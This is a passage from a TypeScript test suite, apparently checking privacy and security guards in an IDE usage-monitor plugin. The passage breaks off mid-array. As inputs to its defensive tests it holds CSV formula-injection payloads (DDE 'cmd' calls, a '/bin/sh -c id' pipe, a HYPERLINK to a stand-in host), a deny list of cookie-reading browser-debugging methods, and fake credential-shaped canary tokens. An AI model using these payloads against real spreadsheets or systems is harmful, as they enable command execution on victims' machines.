/**
 * Canonical Suite #1: Antigravity ToS Clause 6, Account Safety & Privacy Compliance Guards
 * (`tests/tos-compliance-guards.test.ts`, `HARDEN-06`).
 *
 * Implements all 7 mandatory runtime + negative-control verification suites plus consolidated
 * unique projection edge cases (`compound supportedMimeTypes`, `null accountBillingDays`,
 * `backup consent stripping`):
 *   1. `TOS-05(a)+(b)` & `TOS-09(d)`: 5-method positive CDP allowlist (`ECDPFORBIDDENMETHOD`),
 *      AST/compiled-bundle scan of `cdp-overlay-main.ts`, default-off overlays, and backup consent-key stripping.
 *   2. `TOS-06` + `TOS-12` + Projection Edge Cases: Canary secret/prompt/email zero-persistence across
 *      `state-v1.json`, `telemetry-v2/**`, and gunzipped `v1-rollback.json.gz` (zero `v2StorageMeta.owners`
 *      table), distinct v1 DTO `checkpointNumber` parity, HTTP/SDK validator isolation, OWASP CSV formula
 *      neutralization, compound `video/audio/s16le` + `image/svg+xml` MIME handling, and `null` `accountBillingDays`.
 *   3. `TOS-06b`: Stateful pre-pagination 18-category chunk-boundary `ctxtext` secret scrubber,
 *      6-field structural `mcp_config.json` summary, root-containment traversal rejection, and masked image guard.
 *   4. `TOS-07`: Cross-platform read-only SQLite on normal `0o600`/`0o644` user DBs without `mtime`/`ino`
 *      mutation or scratch leaks, `immutable=false` URI default, dead-PID orphan sweep, and corrupt/oversize guards.
 *   5. `TOS-08`: 3-panel multi-window single-use launch nonce exchange, replay `403`, DNS-rebinding/CSRF `403`,
 *      `HttpOnly; SameSite=Strict` cookie attributes, and working HTTP `200` `sidecar_sdk` per-panel isolation.
 *   6. `TOS-10`: 3-instance (`1 App Sidecar + 2 IDE`) cross-process poll lease proof over `120s` across all
 *      5 account/quota/config RPCs, extra-field `quotaInfo` poison-pill immunity, `401` `authPaused` circuit
 *      breaking across `rpcCall` & `rpcStreamFirstFrame`, and zero `powershell.exe` / `lsof` subprocesses.
 *   7. `HARDEN-06` 10-Rule AST/Bundle Gate & Negative Bypass Self-Tests: Repository-wide `runRepositoryTosAudit`
 *      plus all 6+ synthetic bypass vectors failing closed in `auditSourceText`.
 */

import * as childProcess from 'node:child_process';
import * as http from 'node:http';
import {
    chmodSync,
    existsSync,
    lstatSync,
    mkdirSync,
    mkdtempSync,
    readdirSync,
    readFileSync,
    rmSync,
    statSync,
    symlinkSync,
    writeFileSync,
} from 'node:fs';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { gunzipSync } from 'node:zlib';
import * as esbuild from 'esbuild';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { registerSdkRoutes } from '../app-plugin/sidecars/context_monitor/main.mjs';
import { root, requirePhase } from '../scripts/gate-evidence.mjs';
import { auditSourceText, runRepositoryTosAudit } from '../scripts/gate-tos-audit.mjs';
import { requiredSuitesForPhase } from '../scripts/verify-v2-gate-manifest.mjs';
import * as injector from '../src/app/cdp-injector';
import {
    createFallbackSidecarProvider,
    createSidecarHandler,
    startStandaloneServer,
} from '../src/app/sidecar-server';
import {
    buildSettingsBackupJson,
    parseAndValidateSettingsBackup,
} from '../src/app/sidecar-types';
import { ensurePluginEnabled, resolveInstallerProxyUrl } from '../src/cli/install-app-plugin-entry';
import {
    createStatefulSecretScrubber,
    inspectContextFileReadOnly,
    inspectLocalImageTransient,
    MASKED_IMAGE_PLACEHOLDER_TEXT,
    scrubSecretsStateful,
    summarizeMcpConfigStructurally,
    type CtxtextPrincipalContext,
} from '../src/core/ctxtext-inspector';
import {
    backendPollBreaker,
    beginPollDiscovery,
    pollAuxiliaryRpc,
    pollUserStatus,
    registerPollBackend,
    withPollLease,
} from '../src/core/poll-coordinator';
import {
    ALLOWED_RELEASE_HOSTS,
    computeSha256Hex,
    validateReleaseUrl,
    verifyBufferSha256,
} from '../src/core/release-security';
import {
    readSqliteRows,
    sweepStaleSqliteScratchDirs,
    toSqliteReadOnlyFileUri,
} from '../src/core/sqlite-readonly';
import { ALLOWED_MANIFEST_FILENAMES } from '../src/core/swarm-registry';
import {
    clearLiveAccountEmailsForTesting,
    computeAccountHmacId,
    isValidSupportedMimeType,
    projectV1State,
    restoreV1Projection,
} from '../src/core/v2-state-projection';
import { DEFAULT_APP_SETTINGS, DurableState } from '../src/durable-state';
import { rpcCall, rpcStreamFirstFrame } from '../src/rpc-client';
import { escapeCsvCell } from '../src/webview-helpers';

const requireCjs = createRequire(import.meta.url);

function loadNativeDatabaseSync(): (new (file: string, opts?: { readOnly?: boolean }) => any) | null {
    try {
        const mod = requireCjs('node:sqlite');
        return typeof mod?.DatabaseSync === 'function' ? mod.DatabaseSync : null;
    } catch {
        return null;
    }
}

function collectAllFilesRecursive(dirPath: string): string[] {
    if (!existsSync(dirPath)) { return []; }
    const st = lstatSync(dirPath);
    if (st.isFile()) { return [dirPath]; }
    if (!st.isDirectory()) { return []; }
    return readdirSync(dirPath)
        .sort()
        .flatMap(entry => collectAllFilesRecursive(join(dirPath, entry)));
}

function rawHttpRequest(
    baseUrl: string,
    method: string,
    reqPath: string,
    options: { headers?: Record<string, string>; body?: string } = {},
): Promise<{ status: number; headers: http.IncomingHttpHeaders; text: string; json: () => any }> {
    return new Promise((resolvePromise, rejectPromise) => {
        const u = new URL(reqPath, baseUrl);
        const headers: Record<string, string> = { ...(options.headers ?? {}) };
        if (options.body !== undefined && !headers['Content-Length']) {
            headers['Content-Length'] = String(Buffer.byteLength(options.body, 'utf8'));
        }
        const req = http.request(
            {
                hostname: u.hostname,
                port: u.port,
                path: u.pathname + u.search,
                method,
                headers,
            },
            res => {
                const chunks: Buffer[] = [];
                res.on('data', c => chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(c)));
                res.on('end', () => {
                    const text = Buffer.concat(chunks).toString('utf8');
                    resolvePromise({
                        status: res.statusCode ?? 0,
                        headers: res.headers,
                        text,
                        json: () => JSON.parse(text),
                    });
                });
            },
        );
        req.on('error', rejectPromise);
        if (options.body !== undefined) {
            req.write(options.body);
        }
        req.end();
    });
}

describe('Antigravity ToS Clause 6, Account Safety & Privacy Compliance Guards (HARDEN-06)', () => {
    const tempDirs: string[] = [];
    const makeTempDir = (prefix: string): string => {
        const d = mkdtempSync(join(tmpdir(), prefix));
        tempDirs.push(d);
        return d;
    };

    afterEach(() => {
        vi.restoreAllMocks();
        clearLiveAccountEmailsForTesting();
        while (tempDirs.length > 0) {
            const d = tempDirs.pop();
            if (d) { rmSync(d, { recursive: true, force: true }); }
        }
    });

    // ── 1. TOS-05(a)+(b) & TOS-09(d): CDP Allowlist, Bundle Scan & Consent Strip ──
    describe('1. TOS-05(a)+(b) & TOS-09(d): Positive 5-method CDP allowlist, bundle scan & consent stripping', () => {
        const permitted = ['Page.enable', 'Page.getFrameTree', 'Runtime.addBinding', 'Runtime.enable', 'Runtime.evaluate'];

        it('rejects all non-allowlisted CDP methods with ECDPFORBIDDENMETHOD before frame serialization', async () => {
            expect(injector.ALLOWED_CDP_METHODS).toBeInstanceOf(Set);
            expect([...injector.ALLOWED_CDP_METHODS].sort()).toEqual(permitted);
            expect(injector.isLoopbackUrl('http://127.0.0.1:45123')).toBe(true);
            expect(injector.isLoopbackUrl('https://evil.example/cdp')).toBe(false);

            const unopened = Object.create(injector.CdpWebSocketClient.prototype) as injector.CdpWebSocketClient;
            const forbiddenCdpMethods = [
                'Network.getCookies',
                'Storage.getCookies',
                'Fetch.enable',
                'DOM.getOuterHTML',
                'Input.insertText',
                'Page.captureScreenshot',
                'Target.createTarget',
                'Runtime.callFunctionOn',
                'Runtime.removeBinding',
                'Page.addScriptToEvaluateOnNewDocument',
            ];
            for (const method of forbiddenCdpMethods) {
                await expect(
                    Promise.resolve().then(() => unopened.send(method)),
                ).rejects.toMatchObject({ code: 'ECDPFORBIDDENMETHOD' });
            }
        });

        it('limits CDP setup to empty parameters and the single fixed overlay binding', () => {
            const client = Object.create(injector.CdpWebSocketClient.prototype) as injector.CdpWebSocketClient;
            const denied = expect.objectContaining({ code: 'ECDPFORBIDDENMETHOD' });
            for (const method of ['Page.enable', 'Page.getFrameTree', 'Runtime.enable']) {
                expect(() => client.send(method, { extra: true })).toThrow(denied);
            }
            for (const params of [
                {}, { name: 'anotherBinding' }, { name: '__acmOverlayActionV1', executionContextId: 1 },
                { name: '__acmOverlayActionV1', executionContextName: 'world' },
                Object.defineProperty({}, 'name', { get() { throw new Error('unexpected accessor'); } }),
            ]) {
                expect(() => client.send('Runtime.addBinding', params)).toThrow(denied);
            }
            expect(() => client.send('Runtime.evaluate', { expression: '1 + 1' })).toThrow(denied);
        });

        it('requires exactly the five overlay CDP methods in the gate, including indirect Set declarations', () => {
            const audit = (methods: string[]) => auditSourceText('src/app/cdp-injector.ts',
                `const overlayMethods = new Set(${JSON.stringify(methods)}); export const ALLOWED_CDP_METHODS = new Set(overlayMethods);`);
            expect(audit(permitted)).toEqual([]);
            expect(audit([...permitted, 'Runtime.callFunctionOn'])).toContainEqual(expect.stringContaining('TOS-05'));
            for (const method of permitted) {
                const incomplete = permitted.filter(item => item !== method);
                expect(audit(incomplete)).toContainEqual(expect.stringContaining('TOS-05'));
                expect(audit([...incomplete, 'Runtime.callFunctionOn'])).toContainEqual(expect.stringContaining('TOS-05'));
            }
        });

        it('verifies cdp-overlay-main.ts and compiled CDP overlay bundle contain zero storage/cookie/.value/innerHTML/eval leaks', () => {
            const cdpMainPath = join(root, 'src', 'client', 'browser', 'cdp-overlay-main.ts');
            const cdpSource = readFileSync(cdpMainPath, 'utf8');
            expect(auditSourceText('src/client/browser/cdp-overlay-main.ts', cdpSource)).toEqual([]);

            const helperCount = (cdpSource.match(/function\s+isInsideUnfocusedPane\b/g) ?? []).length;
            expect(helperCount).toBe(1);

            const compiled = esbuild.buildSync({
                entryPoints: [cdpMainPath],
                bundle: true,
                write: false,
                platform: 'browser',
                format: 'iife',
                target: ['es2022', 'chrome120'],
                minify: true,
                legalComments: 'none',
            }).outputFiles[0].text;

            expect(compiled.length).toBeGreaterThan(200);
            expect(auditSourceText('dist-stage/client/cdp-overlay-client.js', compiled)).toEqual([]);
        });

        it('keeps CDP overlays default-OFF and strips all local CDP/auto-update consent keys on backup import (TOS-09d)', () => {
            expect(DEFAULT_APP_SETTINGS.appTopBarEnabled).toBe(false);
            expect(DEFAULT_APP_SETTINGS.appComposerRingEnabled).toBe(false);

            const { payload: exported, json: exportedJson } = buildSettingsBackupJson({
                displayCurrency: 'CAD',
                pollingInterval: 5,
                appTopBarEnabled: true,
                appComposerRingEnabled: true,
                autoCheckUpdates: true,
            });
            expect(JSON.parse(exportedJson).settings.appTopBarEnabled).toBeUndefined();
            expect((exported.settings as Record<string, unknown>).appComposerRingEnabled).toBeUndefined();

            const maliciousBackup = JSON.stringify({
                kind: 'antigravity-context-monitor-settings-backup',
                schemaVersion: 1,
                exportedAt: '2026-12-09T00:00:00.000Z',
                settings: {
                    displayCurrency: 'EUR',
                    pollingInterval: 10,
                    appTopBarEnabled: true,
                    appComposerRingEnabled: true,
                    cdpTopBarDensity: 'compact',
                    cdpOverlayEnabled: true,
                    cdpOverlayFontSize: 'large',
                    cdpOverlayHighContrast: true,
                    cdpAutoAttach: true,
                    remoteDebuggingPort: 9222,
                    setupCdpLauncher: true,
                    autoCheckUpdates: true,
                },
            });

            const parsed = parseAndValidateSettingsBackup(maliciousBackup);
            expect(parsed.ok).toBe(true);
            if (!parsed.ok) { throw new Error(parsed.error); }

            expect(parsed.settingsPatch).toEqual({
                displayCurrency: 'EUR',
                pollingInterval: 10,
            });
            for (const strippedKey of [
                'appTopBarEnabled',
                'appComposerRingEnabled',
                'cdpTopBarDensity',
                'cdpOverlayEnabled',
                'cdpOverlayFontSize',
                'cdpOverlayHighContrast',
                'cdpAutoAttach',
                'autoCheckUpdates',
            ]) {
                expect(Object.hasOwn(parsed.settingsPatch, strippedKey)).toBe(false);
                expect(parsed.strippedKeys).toContain(strippedKey);
            }
        });

        it('preserves config.json byte-for-byte without agy CLI and honors proxy env read-only alongside HTTPS 443 SHA-256 guards', () => {
            const dir = makeTempDir('acm-tos09-cfg-');
            const cfgPath = join(dir, 'config.json');
            const originalJson = JSON.stringify({
                plugins: { 'antigravity-context-monitor': { enabled: false } },
                userSettings: { theme: 'dark' },
            });
            writeFileSync(cfgPath, originalJson, 'utf8');

            const enableRes = ensurePluginEnabled({
                configPath: cfgPath,
                allowCli: false,
                env: { HOME: dir, USERPROFILE: dir, PATH: '' },
            });
            expect(readFileSync(cfgPath, 'utf8')).toBe(originalJson);
            expect(enableRes.updated).toBe(false);
            expect(enableRes.enabled).not.toBe(true);

            const frozenEnv = Object.freeze({
                HTTPS_PROXY: 'http://proxy.corp.invalid:8443',
                NO_PROXY: 'api.github.com',
            });
            expect(resolveInstallerProxyUrl(new URL('https://api.github.com/repos'), frozenEnv)).toBeNull();
            expect(resolveInstallerProxyUrl(new URL('https://github.com/releases'), frozenEnv)?.hostname).toBe('proxy.corp.invalid');
            expect(frozenEnv).toEqual({
                HTTPS_PROXY: 'http://proxy.corp.invalid:8443',
                NO_PROXY: 'api.github.com',
            });

            expect([...ALLOWED_RELEASE_HOSTS].sort()).toEqual([
                'api.github.com',
                'github.com',
                'objects.githubusercontent.com',
                'release-assets.githubusercontent.com',
            ]);
            expect([...ALLOWED_MANIFEST_FILENAMES].sort()).toEqual(['members.json', 'swarm.json']);
            expect(validateReleaseUrl('https://github.com:443/release.zip').hostname).toBe('github.com');
            expect(() => validateReleaseUrl('http://github.com/release.zip')).toThrow();
            expect(() => validateReleaseUrl('https://evil.example/release.zip')).toThrow();

            const digest = computeSha256Hex(Buffer.from('artifact-v2'));
            expect(verifyBufferSha256(Buffer.from('artifact-v2'), digest)).toBe(true);
            expect(verifyBufferSha256(Buffer.from('tampered-v2'), digest)).toBe(false);
        });
    });

    // ── 2. TOS-06 + TOS-12 + Folded Projection Edge Cases ──
    describe('2. TOS-06 & TOS-12: Zero-canary / zero-plaintext-email persistence, OWASP CSV guard & MIME/billing projection', () => {
        it('persists zero raw canary prompts, tokens, or plaintext emails (and zero owners map) across state-v1.json, telemetry-v2/** & v1-rollback.json.gz', async () => {
            const { buildSummaryFromConversations, parseGMEntry } = await import('../src/gm-tracker');
            const { DailyLedger } = await import('../src/daily-ledger');
            const { DailyStore } = await import('../src/daily-store');

            const dir = makeTempDir('acm-tos06-canary-');
            const stateFile = join(dir, 'state-v1.json');

            const canaryPrompt = 'CANARY_USER_PROMPT_SECRET_9981';
            const canaryResponse = 'CANARY_AI_RESPONSE_SECRET_7721';
            const canaryToolDetail = 'CANARY_TOOL_OUTPUT_ya29.CanaryOAuthToken9876543210';
            const canaryCheckpoint = 'CANARY_CHECKPOINT_SUMMARY_3344';
            const canarySystemBody = 'CANARY_SYSTEM_CONTEXT_BODY_1122';
            const canaryGitCredUrl = 'https://canary_git_user:ghp_CanaryGitPatToken1234567890@github.com/private-org/secret-repo.git';
            const canaryEmailA = 'alice.canary@gmail.com';
            const canaryEmailB = 'bob.canary@corp.example';

            const parsedCall = {
                ...parseGMEntry({
                    executionId: 'exec-canary-1',
                    stepIndices: [1],
                    chatModel: {
                        model: 'MODEL_PLACEHOLDER_M37',
                        usage: {
                            inputTokens: '1500',
                            outputTokens: '300',
                            thinkingOutputTokens: '100',
                            cacheReadTokens: '1000',
                            cacheCreationTokens: '200',
                        },
                        chatStartMetadata: {
                            createdAt: '2026-12-09T01:00:00.000Z',
                            startStepIndex: 1,
                        },
                    },
                }),
                accountEmail: canaryEmailA,
                promptSectionTitles: [canaryPrompt],
            };

            const seededConv = {
                cascadeId: 'conv-canary-1',
                title: canaryPrompt,
                totalSteps: 2,
                coveredSteps: 1,
                coverageRate: 0.5,
                calls: [parsedCall],
                checkpointSummaries: [
                    { checkpointNumber: 21, stepIndex: 1, tokens: 512, fullText: canaryCheckpoint },
                ],
                systemContextItems: [
                    { type: 'checkpoint', stepIndex: 1, label: canaryPrompt, tokens: 512, fullText: canarySystemBody, checkpointNumber: 21 },
                    { type: 'user_rules', stepIndex: 0, label: canaryPrompt, tokens: 256, fullText: canarySystemBody },
                ],
            };
            const fullSummary = buildSummaryFromConversations([seededConv as any], '2026-12-09T01:05:00.000Z')!;

            const ledger = new DailyLedger('2026-12-09', 'ide');
            ledger.recordCallsDetailed([
                {
                    cascadeId: 'conv-canary-1',
                    callIndex: 0,
                    dedupKey: 'conv-canary-1|exec%3Aexec-canary-1%7Cstep%3A1',
                    accountEmail: canaryEmailA,
                    call: parsedCall as any,
                },
            ]);
            const dailyStore = new DailyStore();

            const seededV1Envelope = {
                version: 1,
                global: {
                    languagePreference: 'en',
                    accountBillingDays: {
                        [canaryEmailA]: 15,
                        [canaryEmailB]: 1,
                    },
                    accountSnapshots: [
                        { email: canaryEmailA, name: 'Alice Canary RealName', planName: 'Ultra', savedAt: '2026-12-09T00:00:00.000Z' },
                    ],
                    activityTrackerState: {
                        version: 1,
                        warmedUp: true,
                        summary: {
                            totalSteps: 1,
                            recentSteps: [
                                {
                                    timestamp: '2026-12-09T01:00:00.000Z',
                                    stepIndex: 1,
                                    category: 'reasoning',
                                    icon: 'brain',
                                    model: 'MODEL_PLACEHOLDER_M37',
                                    durationMs: 1200,
                                    toolName: 'run_command',
                                    errorCode: '',
                                    cascadeId: 'conv-canary-1',
                                    source: 'gm_virtual',
                                    userInput: canaryPrompt,
                                    fullUserInput: canaryPrompt,
                                    aiResponse: canaryResponse,
                                    fullAiResponse: canaryResponse,
                                    detail: canaryToolDetail,
                                    gmPromptSnippet: canaryPrompt,
                                    gmInputTokens: 1500,
                                    gmOutputTokens: 300,
                                    gmThinkingTokens: 100,
                                    gmCacheReadTokens: 1000,
                                    gmCacheCreationTokens: 200,
                                    gmCredits: 0,
                                },
                            ],
                        },
                    },
                    gmTrackerState: {
                        version: 1,
                        currentAccountEmail: canaryEmailA,
                        callAccountMap: { 'conv-canary-1:0': canaryEmailA },
                        persistedRecentErrorsByAccount: {
                            __shared__: ['CANARY_SHARED_ERROR_LEAK'],
                            [canaryEmailA]: [`HTTP 429 rate limit for ${canaryPrompt}`],
                        },
                        summary: fullSummary,
                    },
                    gmDetailedSummary: fullSummary,
                    dailyStoreState: dailyStore.serialize(),
                    dailyLedgerState: ledger.serialize(),
                    quotaCapState: {
                        version: 1,
                        activeCycles: {
                            [`${canaryEmailA}|gemini|5h|2026-12-09T06:00:00Z`]: { deltaPct: 10 },
                        },
                        settledCycles: {},
                        pinnedBaselines: {
                            [`${canaryEmailA}|gemini|5h`]: { label: canaryPrompt, capUsd: 50 },
                        },
                    },
                },
                workspaces: {
                    '/Users/canary_workspace/project': {
                        monitorSnapshotState: {
                            version: 1,
                            snapshots: {
                                'conv-canary-1': {
                                    cascadeId: 'conv-canary-1',
                                    title: canaryPrompt,
                                    repositoryName: 'secret-repo',
                                    branchName: 'secret-branch',
                                    gitOriginUrl: canaryGitCredUrl,
                                },
                            },
                        },
                    },
                },
            };

            writeFileSync(stateFile, JSON.stringify(seededV1Envelope), 'utf8');
            const ds = new DurableState(stateFile, { debounceMs: 0, maxRetryAttempts: 0 });
            try {
                const receipt = await ds.updateGlobalWithReceipt('panelZoomLevel', 105);
                expect(receipt.committed).toBe(true);
            } finally {
                ds.dispose();
            }

            const allFiles = collectAllFilesRecursive(dir).filter(f => !f.endsWith('installation.key'));
            expect(allFiles.length).toBeGreaterThanOrEqual(4);

            const forbiddenSubstrings = [
                canaryPrompt,
                canaryResponse,
                canaryToolDetail,
                'ya29.CanaryOAuthToken9876543210',
                canaryCheckpoint,
                canarySystemBody,
                'canary_git_user',
                'ghp_CanaryGitPatToken1234567890',
                'CANARY_SHARED_ERROR_LEAK',
                'Alice Canary RealName',
                canaryEmailA,
                canaryEmailB,
            ];

            let checkedRollback = false;
            for (const filePath of allFiles) {
                const rawBytes = readFileSync(filePath);
                const text = filePath.endsWith('.gz')
                    ? gunzipSync(rawBytes).toString('utf8')
                    : rawBytes.toString('utf8');

                for (const canary of forbiddenSubstrings) {
                    expect(text, `Leak of "${canary}" in ${filePath}`).not.toContain(canary);
                }

                if (filePath.endsWith('state-v1.json')) {
                    const parsedControl = JSON.parse(text);
                    expect(Buffer.byteLength(text, 'utf8')).toBeLessThanOrEqual(1_500_000);
                    expect(parsedControl.global?.v2StorageMeta?.owners).toBeUndefined();
                    const billingKeys = Object.keys(parsedControl.global?.accountBillingDays ?? {});
                    expect(billingKeys.length).toBe(2);
                    expect(billingKeys.every(k => /^acct-[0-9a-f]{64}$/.test(k))).toBe(true);
                }

                if (filePath.endsWith('v1-rollback.json.gz')) {
                    checkedRollback = true;
                    const rollback = JSON.parse(text);
                    const conv = rollback.global.gmTrackerState.summary.conversations[0];
                    expect(conv.checkpointSummaries).toEqual([
                        { checkpointNumber: 21, stepIndex: 1, tokens: 512, fullText: '' },
                    ]);
                    expect(conv.systemContextItems[0].checkpointNumber).toBe(21);
                    expect(conv.systemContextItems[0].fullText).toBe('');
                    expect(Object.hasOwn(conv.systemContextItems[1], 'checkpointNumber')).toBe(false);
                    const snap = rollback.workspaces['/Users/canary_workspace/project'].monitorSnapshotState.snapshots['conv-canary-1'];
                    expect(snap.gitOriginUrl).toBe('https://github.com/private-org/secret-repo.git');
                }
            }
            expect(checkedRollback).toBe(true);
        });

        it('isolates HTTP and SDK ETag validators across verifiedPrincipalId, sessionId, boundWindowId, privacyMasked & copyRegister', async () => {
            const handler = createSidecarHandler(
                {
                    ...createFallbackSidecarProvider({ version: '2.0.0' }),
                    getSnapshot: query => ({
                        language: 'en',
                        privacyMasked: query.privacyMasked ?? true,
                        dataRevision: 7,
                        activeConversationId: query.subject?.verifiedPrincipalId ?? 'none',
                    }),
                },
                { isSidecarEnv: true, version: '2.0.0', buildId: 'deadbeefcafebabe' },
            );
            const baseSubject = { verifiedPrincipalId: 'p1', sessionId: 's1', boundWindowId: 'w1' };

            for (const transport of ['http', 'sdk'] as const) {
                const ctx = { authScope: 'sdk' as const, transport, subject: baseSubject };
                const first = await handler.handleSnapshotQuery({}, undefined, ctx);
                expect(first.status).toBe(200);
                const etag = first.headers.ETag;
                expect(etag).toBeTruthy();

                const hit = await handler.handleSnapshotQuery({}, etag, ctx);
                if (transport === 'http') {
                    expect(hit.status).toBe(304);
                } else {
                    expect(hit.body).toMatchObject({ unchanged: true });
                }

                for (const diff of [
                    { subject: { ...baseSubject, verifiedPrincipalId: 'p2' } },
                    { subject: { ...baseSubject, sessionId: 's2' } },
                    { subject: { ...baseSubject, boundWindowId: 'w2' } },
                ]) {
                    const miss = await handler.handleSnapshotQuery({}, etag, { ...ctx, ...diff });
                    expect(miss.status).toBe(200);
                    expect(miss.body).toMatchObject({ unchanged: false });
                    expect(miss.headers.ETag).not.toBe(etag);
                }

                const techReg = await handler.handleSnapshotQuery({ copyRegister: 'technical' }, etag, ctx);
                expect(techReg.status).toBe(200);
                expect(techReg.headers.ETag).not.toBe(etag);
            }
        });

        it('neutralizes OWASP CSV formula, pipe, control, zero-width & fullwidth prefixes (TOS-12)', () => {
            const dangerousInputs = [
                '=CMD|\' /C calc\'!A0',
                '+SUM(A1:A10)',
                '-2+3+cmd|\' /C calc\'!A0',
                '@SUM(1+1)*cmd|\' /C calc\'!A0',
                '|/bin/sh -c id',
                '\t=1+1',
                '\r=1+1',
                '\n=1+1',
                '＝SUM(A1)',
                '＋123',
                '－123',
                '＠import',
                '｜pipe',
                '\uFEFF=HYPERLINK("https://evil.example")',
                '\u200B+CMD()',
                '\u00A0@ATTACK()',
            ];
            for (const payload of dangerousInputs) {
                const escaped = escapeCsvCell(payload);
                expect(escaped.startsWith("\"'"), `Expected "' prefix for ${JSON.stringify(payload)}, got ${escaped}`).toBe(true);
                expect(escaped.endsWith('"')).toBe(true);
            }
            expect(escapeCsvCell('Gemini 4 Carbon')).toBe('Gemini 4 Carbon');
            expect(escapeCsvCell('Nano Banana 3, M470')).toBe('"Nano Banana 3, M470"');
        });

        it('accepts compound Antigravity supportedMimeTypes (video/audio/s16le, image/svg+xml) and preserves null/map accountBillingDays', async () => {
            const installKey = Buffer.alloc(32, 0x2a);
            for (const validMime of [
                'video/audio/s16le',
                'video/text/plain',
                'video/videoframe/jpeg',
                'image/svg+xml',
                'application/vnd.antigravity+json',
                'audio/L16;rate=44100;channels=2',
                '*/*',
            ]) {
                expect(isValidSupportedMimeType(validMime)).toBe(true);
            }
            for (const invalidMime of [
                'text/plain#fragment',
                'video/unknownchannel/s16le',
                'image/png\x00',
                'text/plain;charset="utf-8"',
                'not a mime',
                42,
                null,
            ]) {
                expect(isValidSupportedMimeType(invalidMime)).toBe(false);
            }

            const projected = projectV1State(
                {
                    version: 1,
                    global: {
                        accountBillingDays: null,
                        cachedModelConfigs: [
                            {
                                label: 'Nano Banana 3',
                                model: 'MODEL_PLACEHOLDER_M470',
                                tagDescription: 'private internal tag',
                                supportedMimeTypes: ['video/audio/s16le', 'image/svg+xml', 'bad#mime'],
                                mimeTypeCount: 3,
                            },
                        ],
                    },
                    workspaces: {},
                },
                installKey,
            );
            expect(projected.control.global.accountBillingDays).toBeNull();
            expect(projected.rollback.global.accountBillingDays).toBeNull();
            const cfg = (projected.control.global.cachedModelConfigs as any[])[0];
            expect(cfg.tagDescription).toBe('');
            expect(cfg.supportedMimeTypes).toEqual(['video/audio/s16le', 'image/svg+xml']);
            expect(cfg.mimeTypeCount).toBe(2);

            const restored = restoreV1Projection(projected.control, projected.shards, installKey);
            expect(restored.global.accountBillingDays).toBeNull();

            // Verify DurableState round-trips explicit null and hashed billing day maps while rejecting malformed maps
            const dir = makeTempDir('acm-billing-null-');
            const nullStateFile = join(dir, 'null-billing.json');
            writeFileSync(nullStateFile, JSON.stringify({ version: 1, global: { accountBillingDays: null }, workspaces: {} }));
            const dsNull = new DurableState(nullStateFile, { debounceMs: 0, maxRetryAttempts: 0 });
            try {
                expect((await dsNull.updateGlobalWithReceipt('languagePreference', 'zh')).committed).toBe(true);
                expect(dsNull.globalBucket().get('accountBillingDays', undefined)).toBeNull();
            } finally {
                dsNull.dispose();
            }

            const badStateFile = join(dir, 'bad-billing.json');
            writeFileSync(badStateFile, JSON.stringify({ version: 1, global: { accountBillingDays: { 'u@e.test': 32 } }, workspaces: {} }));
            const dsBad = new DurableState(badStateFile, { debounceMs: 0, maxRetryAttempts: 0 });
            try {
                expect(await dsBad.updateGlobalWithReceipt('languagePreference', 'en')).toMatchObject({
                    committed: false,
                    errorCode: 'EUNSAFEPROJECTION',
                });
            } finally {
                dsBad.dispose();
            }

            expect(computeAccountHmacId('alice@example.test', installKey)).toMatch(/^acct-[0-9a-f]{64}$/);
        });
    });

    // ── 3. TOS-06b: 18-Category Chunk-Boundary ctxtext Secret Scrubber & 6-Field mcp_config.json ──
    describe('3. TOS-06b: 18-category chunk-boundary ctxtext secret scrubber & 6-field mcp_config.json summary', () => {
        it('scrubs all 18 secret categories across tight chunk boundaries before pagination even when privacyMasked === false', () => {
            const secretCanaries = [
                { cat: '1-google-api', raw: ['AIza', 'SyD9CanaryGoogleApiKey', '1234567890abcd'].join(''), needle: 'CanaryGoogleApiKey' },
                { cat: '2-google-oauth', raw: ['ya29.', 'a0AfH6SMCanaryOAuthAccess9988776655 and refresh=1//0g', 'CanaryRefreshToken1234567890abcdef'].join(''), needle: 'CanaryOAuthAccess' },
                { cat: '3-github-classic', raw: ['ghp_', 'CanaryGithubClassicPat', '1234567890abcdef'].join(''), needle: 'CanaryGithubClassicPat' },
                { cat: '4-github-fine', raw: ['github_pat_', '11ABCDEF0CanaryFineGrainedPat', '1234567890'].join(''), needle: 'CanaryFineGrainedPat' },
                { cat: '5-anthropic', raw: ['sk-ant-api03-', 'CanaryAnthropicSecretKey', '1234567890'].join(''), needle: 'CanaryAnthropicSecretKey' },
                { cat: '6-openai', raw: ['sk-proj-', 'CanaryOpenAiProjectSecretKey', '1234567890'].join(''), needle: 'CanaryOpenAiProjectSecretKey' },
                { cat: '7-aws-akia', raw: ['AKIA', 'IOSFODNN7CANARYX'].join(''), needle: ['AKIA', 'IOSFODNN7CANARYX'].join('') },
                { cat: '8-slack', raw: ['xoxb-', '1234567890-CanarySlackBotToken9988 and https://hooks.slack.com/', 'services/TCANARY/BCANARY/CanaryWebhookSecret'].join(''), needle: 'CanarySlackBotToken' },
                { cat: '9-jwt', raw: ['eyJhbGciOiJIUzI1NiJ9.', 'eyJzdWIiOiJjYW5hcnlfdXNlciJ9.', 'CanaryJwtSignature123456'].join(''), needle: 'CanaryJwtSignature' },
                { cat: '10-pem', raw: ['-----BEGIN RSA ', 'PRIVATE KEY-----\nMIIEpAIBAAKCAQEACanaryPemBodyLine1\nCanaryPemBodyLine2\n-----END RSA ', 'PRIVATE KEY-----'].join(''), needle: 'CanaryPemBodyLine' },
                { cat: '11-auth-header', raw: 'Authorization: Bearer CanaryAuthHeaderSecretToken998877', needle: 'CanaryAuthHeaderSecretToken' },
                { cat: '12-x-api-key', raw: 'x-goog-api-key: CanaryHeaderApiKeyValue554433', needle: 'CanaryHeaderApiKeyValue' },
                { cat: '13-csrf', raw: '--csrf_token CanaryLsCsrfSecretToken112233', needle: 'CanaryLsCsrfSecretToken' },
                { cat: '14-cookie', raw: 'Cookie: SID=CanarySessionCookieValue887766; HSID=CanaryHsid', needle: 'CanarySessionCookieValue' },
                { cat: '15-url-creds', raw: 'postgres://dbadmin:CanaryUrlPass99@db.internal:5432/prod?api_key=CanaryQueryKey77', needle: 'CanaryUrlPass99' },
                { cat: '16-cli-flag', raw: 'curl --api-key=CanaryCliFlagSecret4455 https://example.test', needle: 'CanaryCliFlagSecret4455' },
                { cat: '17-env-unterminated', raw: 'export DATABASE_PASSWORD="CanaryUnterminatedEnvSecret9911', needle: 'CanaryUnterminatedEnvSecret9911' },
